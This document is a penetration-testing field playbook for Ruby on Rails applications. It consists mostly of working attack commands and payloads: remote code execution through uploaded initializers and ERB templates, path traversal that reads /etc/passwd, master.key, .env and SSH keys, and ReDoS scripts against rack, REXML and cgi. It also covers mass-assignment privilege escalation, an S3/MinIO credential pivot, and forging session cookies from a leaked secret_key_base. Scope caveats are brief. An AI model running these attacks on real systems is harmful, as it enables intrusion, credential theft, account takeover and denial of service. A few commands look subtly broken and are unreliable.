# Ruby/Rails Field Playbook

## Version & Precondition Matrix

| Technique | Product | Vulnerable if | Required access |
|---|---|---|---|
| ERB template upload → RCE | Rails app + package installer | Package install writable, mailer renders views | Admin session + CSRF token |
| Active Storage image transform RCE | Rails + `image_processing` + `mini_magick` | Rails < 7.1.5.2 / 7.2.2.2 / 8.0.2.1 | Untrusted params reach transform |
| Rack::Static LFI | rack | rack < 2.2.13 / 3.0.14 / 3.1.12 | `:root` unset/misconfigured |
| Content-Type ReDoS | rack | rack < 3.0.9.1 / 2.2.8.1 | Unbounded header size |
| REXML ReDoS | rexml gem | rexml < 3.3.9 | Endpoint parses XML |
| CGI cookie/escapeElement ReDoS | cgi gem | cgi < 0.3.5.1 / 0.3.7 / 0.4.2 | Any Rack stack |
| google_sign_in open redirect | google_sign_in gem | gem < 1.3.0 | Session-write primitive required |
| Nested mass assignment | Rails | `permit!` on nested object | Any self-service account |
| Camaleon media traversal | Camaleon CMS | Missing/partial path validation | Authenticated user |
| Rails cookie forgery | Rails | `secret_key_base` leaked | File read of `config/master.key` |

---

## File Upload to RCE (Boot-Time Code Execution)

**When to use:** Target is a Rails app where you can write files into `config/`, `config/initializers/`, or any eager-load/boot path that is writable by the web user or by a build pipeline that copies user-controlled content into the image.

1. Locate every upload sink and note the storage destination.
   ```bash
   curl -s -X POST http://target/upload -F 'file=@shell.rb' -b cookie.jar -i
   ```
   Read the response for the stored path, or fetch the file back and compare bytes.
2. Determine whether the stored path is executable by Rails at boot:
   - `config/initializers/*.rb` — executed on every boot.
   - `config/environments/*.rb` — executed on boot of that environment.
   - Any file required by an initializer via `require`/`load`.
3. Verify the write lands under the Rails root (or the container image layer) and is read back:
   ```bash
   curl -s 'http://target/uploads/shell.rb' -o /tmp/shell.rb && sha256sum /tmp/shell.rb
   ```
4. Trigger execution:
   - Restart/redeploy the app if a deploy hook exists.
   - Otherwise request a route that boots a worker process (cache miss / worker recycle) and check for the side effect.
5. Payload shape (keep verbatim, adjust output path):
   ```ruby
   #!/usr/bin/env ruby
   require 'open3'
   out, st = Open3.capture2e('id')
   File.write('/tmp/rb_rce.txt', out)
   ```
6. Confirm and exfiltrate:
   ```bash
   curl -s http://target/uploads/shell.rb >/dev/null; curl -s http://target/tmp/rb_rce.txt
   ```
   If `/tmp` is not web-readable, write to a path under `public/` instead.
7. Also hunt dev/staging builds whose Dockerfile `COPY`s user-uploaded directories into the image.

---

## Package-Installed ERB Templates (Deferred Render → RCE)

**When to use:** A Rails app (e.g. Zammad) lets an authenticated privileged user install a package whose files are written into `app/views/...` and later rendered by a mailer. Installing does not execute the template; rendering does.

1. Confirm the install endpoint and required headers.
   - Admin session cookie + `X-CSRF-Token` echoed from an application response.
   - Multipart body with a `file_upload` file part and a JSON `files` entry.
2. Install a template that writes its own source to disk at render time:
   ```bash
   curl -s -X POST 'http://target/api/v1/packages' \
     -b cookie.jar \
     -H "X-CSRF-Token: $CSRF" \
     -F 'file_upload=@package.zpm;type=application/octet-stream' \
     -F 'files={"location":"app/views/mailer/password_reset/en.html.erb.custom","content":"<BASE64_ERB_SOURCE>"}'
   ```
   `<BASE64_ERB_SOURCE>` is the base64 of the ERB payload below.
 ```erb
   <%= ::File.write('/tmp/zammad_rce.txt', `id`) %>
   ```
3. Trigger the render with a real target account:
   ```bash
   curl -s -X POST 'http://target/api/v1/users/password_reset' \
     -b cookie.jar -H "X-CSRF-Token: $CSRF" \
     -H 'Content-Type: application/json' \
     -d '{"username":"victim@example.com"}'
   ```
   The mailer renders the installed view as the application service account.
4. Preconditions checklist:
   - Package path accepted by the installer (the `.custom` extension for that view).
   - Permission to install packages (admin role or equivalent).
   - A functioning password-reset mailer (else the view never renders).
5. Verify side effect locally on the target (or via another read primitive):
   ```bash
   curl -s http://target/tmp/zammad_rce.txt
   ```
6. Note the distinction: this is writable-template-to-render, not injection into a fixed template's variable.

---

## Active Storage Image Transformation → Command Execution (CVE-2025-24293)

**When to use:** App uses Active Storage with `image_processing` + `mini_magick` and passes untrusted params into variant/transformation methods. Vulnerable Rails: < 7.1.5.2, < 7.2.2.2, < 8.0.2.1.

1. Identify the vulnerable pattern:
   ```ruby
   variant = record.image.variant(params[:t]) rescue nil
   ```
   Where `params[:t]` (transformation/variant name) and/or `params[:v]` (raw ImageMagick args) are attacker-controlled. Confirm `Gemfile.lock`:
   ```bash
   grep -E '^\s+rails \(|mini_magick|image_processing' Gemfile.lock
   ```
2. Enumerate endpoints that accept variant/processing options:
   ```bash
   curl -s 'http://target/users/1/avatar?variant=resize_to_limit:100x100' -b cookie.jar -i
   ```
3. Fuzz the transformation name and raw argument channel for errors or side effects:
   ```bash
   for t in 'resize_to_limit:10x10' 'fill:10x10' 'combine_options:["-write","/tmp/pwn"]' 'foo'; do
     curl -s -o /dev/null -w "%{http_code} $t\n" \
       "http://target/users/1/avatar?variant=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$t")" \
       -b cookie.jar
   done
   ```
4. If you can influence the method name or pass raw ImageMagick arguments to MiniMagick, expect execution on the image processor host. Try classic ImageMagick delegate/file-write options, e.g. `write`, `label`, `profile`, or a delegate-triggering format.
5. If you only have read access to generated variants, attempt blind exfiltration via crafted ImageMagick operations (read a file into the output image or into a written path).
6. Detect code exec: monitor for new files, outbound callbacks, and unexpected ImageMagick error strings in the response.

---

## Rack::Static LFI / Path Traversal (CVE-2025-27610)

**When to use:** Target mounts `Rack::Static` (directly or via a framework) with `:root` unset or misconfigured. Vulnerable rack: < 2.2.13, < 3.0.14, < 3.1.12.

1. Confirm middleware and version:
   ```bash
   grep -E '^\s+rack \(' Gemfile.lock
   grep -rn 'Rack::Static' config.ru config/ 2>/dev/null
   ```
2. Match the mounted URL prefix to the app's static path (common: `/assets`, `/packs`, `/uploads`, or the app root).
3. Probe with encoded traversal:
   ```bash
   curl -s -i --path-as-is 'http://target/assets/%2e%2e/%2e%2e/config/database.yml'
   curl -s -i --path-as-is 'http://target/favicon.ico/..%2f..%2f.env'
   curl -s -i --path-as-is 'http://target/assets/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
   ```
   `--path-as-is` is required so curl does not normalize the traversal client-side.
4. If file contents come back, you have LFI under the resolved `:root` (often the process working directory). Pivot immediately to:
   - `config/master.key`
   - `config/database.yml`
   - `config/storage.yml`
   - `.env`
   - `config/credentials.yml.enc`
5. Remediation notes for the report: upgrade rack; set `:root` explicitly to a public-assets directory only.

---

## Rack Content-Type Parsing ReDoS (CVE-2024-25126)

**When to use:** rack < 3.0.9.1 or < 2.2.8.1 behind a proxy that does not cap header size. Applies to Rails, Sinatra, Hanami, Grape.

1. Confirm the version and the proxy header limit (nginx `large_client_header_buffers`, HAProxy `tune.bufsize`).
2. Send one controlled request with tens of thousands of leading spaces in `Content-Type`:
   ```bash
   python3 - <<'EOF'
   import socket
   s = socket.create_connection(("target", 80), timeout=30)
   s.sendall(b"GET / HTTP/1.1\r\nHost: target\r\nContent-Type: " + b" " * 50000 + b"\r\n\r\n")
   s.settimeout(30)
   print(s.recv(4096))
   EOF
   ```
3. Observe: one Puma/Unicorn worker stays busy; request queue starves; CPU pegs on one core.
4. Keep it to a single low-impact request; repeat only with authorization. Do not assume a WAF blocks the header — it is syntactically valid.
5. Detection: `grep -E '^\s+rack \(' Gemfile.lock` below the fixed versions.

---

## REXML XML Parser ReDoS (CVE-2024-49761)

**When to use:** rexml gem < 3.3.9 (Ruby ≤ 3.1) parses XML from a reachable endpoint — SOAP/XML APIs, SAML, SVG uploads, background jobs.

1. Confirm the gem version:
   ```bash
   grep -E '^\s+rexml \(' Gemfile.lock
   ```
2. Find an endpoint that parses XML:
   ```bash
   curl -s -i -X POST http://target/xml -H 'Content-Type: application/xml' --data '<a/>'
   ```
3. Send the numeric character reference with a long digit run:
   ```bash
   curl -s -i -X POST http://target/xml -H 'Content-Type: application/xml' \
     --data ' &#11111111111111111111111111x41; '
   ```
4. Confirm vulnerability: the request takes seconds to return while worker CPU spikes; low bandwidth, high CPU.
5. Also probe SVG upload and SAML assertion endpoints with the same body — they typically route through REXML too.

---

## CGI Cookie Parsing / escapeElement ReDoS (CVE-2025-27219, CVE-2025-27220)

**When to use:** App uses the `cgi` gem (common default in Rack stacks). Fixed in cgi 0.3.5.1 / 0.3.7 / 0.4.2.

1. Confirm the version:
   ```bash
   grep -E '^\s+cgi \(' Gemfile.lock
   ```
2. Trigger the cookie parser with a huge cookie string containing thousands of delimiters:
   ```bash
   python3 - <<'EOF'
   import socket
   body = b"x=" + b";" * 50000 + b"y"
   s = socket.create_connection(("target", 80), timeout=30)
   s.sendall(b"GET / HTTP/1.1\r\nHost: target\r\nCookie: " + body + b"\r\n\r\n")
   s.settimeout(60)
   print(s.recv(4096))
   EOF
   ```
3. Amplify with keep-alive: send several such requests on one connection to hold workers.
4. For `CGI::Util#escapeElement`, feed untrusted HTML into helper code that escapes output (e.g. comment/display fields) and watch for worker lockup on long crafted strings.
5. Confirm: worker pinned at100% CPU, request timeout while other workers still serve.

---

## google_sign_in Open Redirect Chain (CVE-2025-57821)

**When to use:** `google_sign_in` gem < 1.3.0 plus a separate primitive that can write arbitrary data into the app's cookie-backed session (or flash). No known vector when session state is in a database — check storage first.

1. Confirm the gem and the session store:
   ```bash
   grep -E '^\s+google_sign_in \(' Gemfile.lock
   grep -rn 'session_store\|cookies\[' config/initializers config/application.rb
   ```
2. Determine session storage: cookie-backed (`ActionDispatch::Cookies`, signed/encrypted) → chain is viable; DB-backed → look for a different flash/redirect persistence path.
3. Inject the malformed redirect value into the session/flash key the gem reads after authentication (commonly a `redirect_to`/`return_to` session entry).
4. Complete the OAuth flow.
5. Confirm via the `Location` response header that the server redirects to an attacker origin:
   ```bash
   curl -s -i 'http://target/auth/google/callback?state=...&code=...' -b cookie.jar | grep -i '^location:'
   ```
6. Check whether auth material (token, session id) is echoed into the cross-origin redirect; if so, escalate to account takeover.

---

## Rails Nested Mass Assignment via `permit!` on a Sub-Object

**When to use:** A self-service update endpoint nests params under a prefix (`password[...]`, `profile[...]`, `user[...]`) and the controller calls `update`/`update_attributes` on that nested object after `permit!`.

1. Locate the vulnerable pattern:
   ```ruby
   def updated_ajax
     @user.update(params.require(:password).permit!)
   end
   ```
2. Capture the legitimate request from the app (browser devtools / Burp), note the nested prefix and route.
3. Replay the request with privileged attributes appended under the same prefix:
   ```bash
   curl -s -i -X POST 'http://target/admin/users/5/updated_ajax' \
     -b cookie.jar \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data '_method=patch&password[password]=NewPass123!&password[password_confirmation]=NewPass123!&password[role]=admin'
   ```
4. Try a broad attribute set; typical privilege fields: `role`, `is_admin`, `admin`, `status`, `user_group_id`, `owner_id`, `confirmed`, `team_id`, `tenant_id`.
5. Verify the change took effect by re-reading the object (profile page, API response, admin user list).
6. Sweep other endpoints for the same shape:
   ```bash
   grep -rn 'permit!' app/controllers | grep -v 'permit!'
   ```
   Flag any `permit!` whose argument is a nested `params.require(...)` object rather than the top-level params.

---

## Camaleon Admin Panel → MinIO / S3 Pivot

**When to use:** You hold admin access to a Camaleon (Rails CMS) instance whose storage settings page exposes S3-compatible object store credentials.

1. Open the storage/filesystem settings panel; collect: endpoint URL, access key, secret key, region, bucket names.
2. Configure the AWS CLI against that endpoint:
   ```bash
   aws configure --profile target
   aws configure set endpoint_url http://target:54321 --profile target
   AWS_PROFILE=target aws s3 ls
   AWS_PROFILE=target aws s3 ls s3://internal/
   ```
3. Fingerprint the backend from responses before trusting it: MinIO returns XML errors plus `Server: MinIO` and `x-amz-*` headers.
4. Enumerate for high-value content:
   ```bash
   AWS_PROFILE=target aws s3 ls s3://internal/ --recursive
   AWS_PROFILE=target aws s3 cp s3://internal/.env ./env.bak --no-progress
   ```
5. Hunt for: dotfiles (`.env`, `.git`), SSH keys, application source, database dumps, deployment secrets, cloud credential files.

---

## Camaleon Private-Media Download Path Traversal

**When to use:** Camaleon private-media download controller prepends a fixed prefix and forwards attacker input to the uploader backend without canonicalization. Bug has resurfaced on the AWS/S3 uploader as an incomplete fix (local uploader validated, S3 uploader did not) — always test every storage backend, not just the default.

1. Confirm the pattern in the controller:
   ```ruby
   file = cama_uploader.fetch_file("private/#{params[:file]}")
   send_file file, disposition: 'inline'
   ```
2. Probe with traversal sequences (authenticated user is enough):
   ```bash
   curl -s 'http://target/admin/media/download_private_file?file=../../../etc/passwd' -b cookie.jar
   curl -s 'http://target/admin/media/download_private_file?file=../../../config/master.key' -b cookie.jar
   curl -s 'http://target/admin/media/download_private_file?file=../../../home/app/.ssh/id_ed25519' -b cookie.jar
   ```
3. URL-encode variants if the raw form is filtered:
   ```bash
   curl -s --path-as-is 'http://target/admin/media/download_private_file?file=..%2f..%2f..%2fetc%2fpasswd' -b cookie.jar
   curl -s --path-as-is 'http://target/admin/media/download_private_file?file=....//....//....//etc/passwd' -b cookie.jar
   ```
4. Repeat the same payloads against each configured storage backend (local, S3/AWS, other) — the fix is often backend-specific.
5. High-value targets once file read is confirmed:
   | Path | Value |
   |---|---|
   | `config/master.key` | decrypts `config/credentials.yml.enc` |
   | `config/credentials.yml.enc` | encrypted secrets blob |
   | `config/database.yml` | DB credentials |
   | `config/storage.yml` | storage backend keys |
   | `config/secrets.yml` | legacy secrets |
   | nginx / systemd unit files | runtime user, working directory |
   | `~/.ssh/id_*`, `~/.aws/credentials` | SSH and cloud creds |

---

## Rails Cookie Forgery / Decryption with Leaked `secret_key_base`

**When to use:** You obtained `secret_key_base` (leaked repo, logs, `config/master.key` + `config/credentials.yml.enc`, or a file-read primitive). Rails cookies are encrypted and signed with keys derived from it, so session forgery (roles, user IDs, feature flags) is usually possible.

1. Recover `secret_key_base`:
   ```bash
   cat config/master.key
   ```
   Decrypt the credentials file (Ruby, requires `config/environment`):
   ```bash
   cd /path/to/app && bin/rails credentials:show
   ```
   Or directly:
   ```ruby
   require 'active_support/all'
   require 'active_support/encrypted_configuration'
   key = ActiveSupport::EncryptedConfiguration.new(
     key: File.binread("config/master.key"),
     cipher: "aes-256-gcm",
     secret_key_base: ENV["SECRET_KEY_BASE"] || "unused"
   ).decrypt("config/credentials.yml.enc")
   puts key
   ```
2. Decrypt a modern (AES-256-GCM) cookie:
   ```ruby
   require 'active_support/all'
   require 'active_support/message_encryptor'
   require 'json'

   enc = ActiveSupport::MessageEncryptor.new(
     ENV.fetch("SECRET_KEY_BASE"),
     cipher: "aes-256-gcm",
     serializer: JSON
   )
   puts enc.decrypt_and_verify(ARGV[0])
   ```
3. Encrypt a forged payload:
   ```ruby
   require 'active_support/all'
   require 'active_support/message_encryptor'
   require 'json'

   enc = ActiveSupport::MessageEncryptor.new(
     ENV.fetch("SECRET_KEY_BASE"),
     cipher: "aes-256-gcm",
     serializer: JSON
   )
   payload = { "session_id" => "<victim-id>", "user_id" => 1, "role" => "admin" }
   puts enc.encrypt_and_sign(payload, purpose: "cookie._session") rescue puts enc.encrypt_and_sign(payload)
   ```
   Set the purpose to match the app's cookie store (`:purpose` option in `config/initializers/session_store.rb`).
4. Replay the forged cookie:
   ```bash
   curl -s 'http://target/admin' -b "_app_session=FORGED_VALUE" -i
   ```
5. Legacy fallback: Rails < 4 cookies use a key derived from `secret_key_base` with AES-256-CBC and a Marshal payload; decode with `OpenSSL::Cipher` + `Marshal.load` and keep `ERB`/`Marshal` deserialization out of scope for untrusted payloads.
6. Path from LFI to account takeover: file read `config/master.key` → decrypt credentials → extract `secret_key_base` → forge cookie → authenticated admin.

---

## Triage Checklist (Rails Target)

| Step | Command / probe |
|---|---|
| Rails & gem versions | `grep -E '^\s+(rails|rack|cgi|rexml|google_sign_in|mini_magick|image_processing) \(' Gemfile.lock` |
| Middleware/static mounts | `grep -rn 'Rack::Static\|use ' config.ru config/environments/` |
| Mass assignment sinks | `grep -rn 'permit!\|update_attributes' app/controllers` |
| Upload sinks | `grep -rn 'send_file\|send_data\|send_file' app/controllers` |
| ERB templates in views | `find app/views -name '*.erb'` |
| Reachable XML parsers | `grep -rn 'REXML\|Nokogiri::XML\|\.from_xml\|Saml' app/ lib/` |
| Cookie/session config | `cat config/initializers/session_store.rb config/initializers/cookies_serializer.rb` |
| Debug endpoints | `curl -s http://target/rails/info/routes` |

Run every destructive/reDoS check in a controlled environment, one request at a time, and confirm scope with the client before fuzzing DoS-class techniques against production workers.
